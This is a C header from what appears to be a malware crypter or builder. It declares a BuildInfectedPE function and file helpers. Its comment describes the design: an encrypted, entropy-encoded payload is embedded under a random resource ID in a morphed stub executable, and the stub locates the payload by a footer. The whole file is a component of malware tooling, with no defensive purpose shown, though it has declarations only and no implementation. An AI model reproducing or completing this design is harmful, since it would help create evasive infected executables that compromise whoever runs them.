#ifndef PE_BUILDER_H
#define PE_BUILDER_H

#include <Windows.h>
#include "PayloadFormat.h"

#ifdef __cplusplus
extern "C" {
#endif

/*
 * BuildInfectedPE now receives the complete v2 resource:
 *
 *   entropy_encoded(control_record || payload_record) || PAYLOAD_FOOTER
 *
 * Builder owns metadata construction and AEAD; this module only performs the
 * stub morph, writes the output PE and embeds the resource under a random
 * RT_RCDATA ID.  The Stub locates the suffix by PAYLOAD_FOOTER, not by ID.
 */
BOOL BuildInfectedPE(const char* stubPath, const char* outputPath,
                     const BYTE* resourceBuffer, SIZE_T resourceSize);

BOOL ReadFileToBuffer(const char* filePath, BYTE** outBuffer, DWORD* outSize);
BOOL WriteBufferToFile(const char* filePath, const BYTE* inBuffer, DWORD inSize);

#ifdef __cplusplus
}
#endif

#endif /* PE_BUILDER_H */
